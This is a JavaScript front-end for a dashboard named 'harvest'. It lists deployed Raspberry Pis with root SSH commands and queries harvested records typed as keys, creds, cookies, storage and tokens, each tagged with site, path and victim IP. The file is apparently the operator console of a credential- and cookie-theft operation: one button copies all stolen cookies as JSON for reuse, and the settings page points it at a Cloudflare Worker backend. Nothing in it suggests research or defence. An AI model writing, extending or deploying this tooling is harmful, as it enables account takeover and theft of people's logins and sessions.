const content = document.getElementById("content");
const title = document.getElementById("view-title");
const pollPill = document.getElementById("poll-pill");
const toastEl = document.getElementById("toast");
let view = "pis";
let pollTimer = null;

function toast(msg) {
  toastEl.textContent = msg;
  toastEl.classList.add("show");
  setTimeout(() => toastEl.classList.remove("show"), 1800);
}

function esc(s) {
  const d = document.createElement("div");
  d.textContent = s == null ? "" : String(s);
  return d.innerHTML;
}

function fmtTs(ts) {
  if (!ts) return "—";
  try {
    return new Date(Number(ts)).toISOString().replace("T", " ").slice(0, 19);
  } catch {
    return String(ts);
  }
}

async function renderPis() {
  title.textContent = "Online Pis";
  let rows = [];
  try {
    rows = await window.harvest.pis();
  } catch (e) {
    content.innerHTML = `<div class="empty">Failed to load Pis: ${esc(e.message)}<br>Check Settings.</div>`;
    return;
  }
  const online = rows.filter((p) => p.online).length;
  pollPill.textContent = `${online} online / ${rows.length} known`;
  pollPill.className = "pill" + (online ? " live" : "");

  if (!rows.length) {
    content.innerHTML = `<div class="empty">No Pis have checked in yet. Deploy a Pi and ensure heartbeat reaches the Worker.</div>`;
    return;
  }

  content.innerHTML = `<div class="cards">${rows
    .map((p) => {
      const ssh = p.ssh || (p.tailscale_ip ? `ssh root@${p.tailscale_ip}` : `ssh root@${p.hostname}`);
      return `<div class="card">
        <h3><span class="dot ${p.online ? "on" : ""}"></span>${esc(p.hostname)}</h3>
        <div class="meta">
          status: ${p.online ? "ONLINE" : "offline"}<br>
          last_seen: ${esc(fmtTs(p.last_seen))}<br>
          tailscale: ${esc(p.tailscale_ip || "—")}<br>
          public: ${esc(p.public_ip || "—")}<br>
          ssh: ${esc(ssh)}
        </div>
        <div class="actions">
          <button class="btn primary" data-copy="${esc(ssh)}">Copy SSH</button>
          <button class="btn" data-filter-pi="${esc(p.hostname)}">View harvest</button>
        </div>
      </div>`;
    })
    .join("")}</div>`;

  content.querySelectorAll("[data-copy]").forEach((btn) => {
    btn.addEventListener("click", async () => {
      await window.harvest.copy(btn.getAttribute("data-copy"));
      toast("SSH command copied");
    });
  });
  content.querySelectorAll("[data-filter-pi]").forEach((btn) => {
    btn.addEventListener("click", () => {
      view = "data";
      document.querySelectorAll(".nav-btn").forEach((b) => b.classList.toggle("active", b.dataset.view === "data"));
      renderData({ pi: btn.getAttribute("data-filter-pi") });
    });
  });
}

async function renderData(preset = {}) {
  title.textContent = "Harvest data";
  content.innerHTML = `
    <div class="toolbar">
      <input id="f-site" placeholder="site" value="${esc(preset.site || "")}">
      <input id="f-pi" placeholder="pi id" value="${esc(preset.pi || "")}">
      <input id="f-tid" placeholder="tid">
      <select id="f-type">
        <option value="">all types</option>
        <option>keys</option><option>creds</option><option>field</option>
        <option>cookies</option><option>storage</option><option>tokens</option><option>beacon</option>
      </select>
      <input id="f-q" placeholder="search data…">
      <input id="f-since" type="datetime-local">
      <input id="f-until" type="datetime-local">
      <button class="btn primary" id="f-go">Query</button>
      <button class="btn" id="f-cookies">Copy cookies JSON</button>
    </div>
    <div id="table-wrap"><div class="empty">Run a query</div></div>`;

  const run = async () => {
    const params = {};
    const site = document.getElementById("f-site").value.trim();
    const pi = document.getElementById("f-pi").value.trim();
    const tid = document.getElementById("f-tid").value.trim();
    const type = document.getElementById("f-type").value;
    const q = document.getElementById("f-q").value.trim();
    const since = document.getElementById("f-since").value;
    const until = document.getElementById("f-until").value;
    if (site) params.site = site;
    if (pi) params.pi = pi;
    if (tid) params.tid = tid;
    if (type) params.type = type;
    if (q) params.q = q;
    if (since) params.since = new Date(since).getTime();
    if (until) params.until = new Date(until).getTime();
    params.limit = 300;
    const wrap = document.getElementById("table-wrap");
    try {
      const rows = await window.harvest.query(params);
      window.__lastRows = rows;
      if (!rows.length) {
        wrap.innerHTML = `<div class="empty">No rows</div>`;
        return;
      }
      wrap.innerHTML = `<table class="data"><thead><tr>
        <th>time</th><th>type</th><th>site</th><th>pi</th><th>tid</th><th>ip</th><th>data</th>
      </tr></thead><tbody>
      ${rows
        .map(
          (r) => `<tr>
          <td class="mono">${esc(fmtTs(r.ts))}</td>
          <td><span class="badge ${esc(r.type)}">${esc(r.type)}</span></td>
          <td>${esc(r.site || "")}<div class="meta">${esc(r.path || "")}</div></td>
          <td class="mono">${esc(r.pi || "")}</td>
          <td class="mono">${esc(r.tid || "")}</td>
          <td class="mono">${esc(r.ip || "")}</td>
          <td class="mono">${esc(typeof r.data === "string" ? r.data : JSON.stringify(r.data))}</td>
        </tr>`
        )
        .join("")}
      </tbody></table>`;
    } catch (e) {
      wrap.innerHTML = `<div class="empty">${esc(e.message)}</div>`;
    }
  };

  document.getElementById("f-go").onclick = run;
  document.getElementById("f-cookies").onclick = async () => {
    const rows = (window.__lastRows || []).filter((r) => r.type === "cookies");
    const jar = rows.map((r) => {
      try {
        return JSON.parse(r.data);
      } catch {
        return r.data;
      }
    });
    await window.harvest.copy(JSON.stringify(jar, null, 2));
    toast("Cookie payloads copied");
  };
  if (preset.pi || preset.site) run();
}

async function renderStats() {
  title.textContent = "Stats";
  try {
    const rows = await window.harvest.stats();
    content.innerHTML = `<table class="data"><thead><tr><th>type</th><th>site</th><th>pi</th><th>count</th></tr></thead>
      <tbody>${rows
        .map(
          (r) =>
            `<tr><td>${esc(r.type)}</td><td>${esc(r.site)}</td><td class="mono">${esc(r.pi)}</td><td>${esc(r.c)}</td></tr>`
        )
        .join("")}</tbody></table>`;
  } catch (e) {
    content.innerHTML = `<div class="empty">${esc(e.message)}</div>`;
  }
}

async function renderSettings() {
  title.textContent = "Settings";
  const cfg = await window.harvest.getConfig();
  content.innerHTML = `<div class="settings card" style="max-width:640px">
    <label>Worker URL</label>
    <input id="cfg-url" value="${esc(cfg.workerUrl || "")}" placeholder="https://harvest-api.xxx.workers.dev">
    <label>API key</label>
    <input id="cfg-key" value="${esc(cfg.apiKey || "")}" placeholder="same as wrangler secret API_KEY">
    <div style="margin-top:16px"><button class="btn primary" id="cfg-save">Save</button></div>
    <p class="meta" style="margin-top:16px">SSH tip: once a Pi is online on Tailscale, use the Copy SSH button on the Pis view. Prefer MagicDNS hostnames when enabled on your tailnet.</p>
  </div>`;
  document.getElementById("cfg-save").onclick = async () => {
    await window.harvest.setConfig({
      workerUrl: document.getElementById("cfg-url").value.trim(),
      apiKey: document.getElementById("cfg-key").value.trim(),
    });
    document.getElementById("footer-meta").textContent = "configured";
    toast("Saved");
  };
}

async function route() {
  if (view === "pis") await renderPis();
  else if (view === "data") await renderData();
  else if (view === "stats") await renderStats();
  else await renderSettings();
}

document.querySelectorAll(".nav-btn").forEach((btn) => {
  btn.addEventListener("click", () => {
    view = btn.dataset.view;
    document.querySelectorAll(".nav-btn").forEach((b) => b.classList.toggle("active", b === btn));
    route();
  });
});

document.getElementById("refresh-btn").onclick = () => route();

(async () => {
  const cfg = await window.harvest.getConfig();
  document.getElementById("footer-meta").textContent = cfg.workerUrl ? "configured" : "not configured";
  await route();
  pollTimer = setInterval(() => {
    if (view === "pis") renderPis();
  }, 10000);
})();
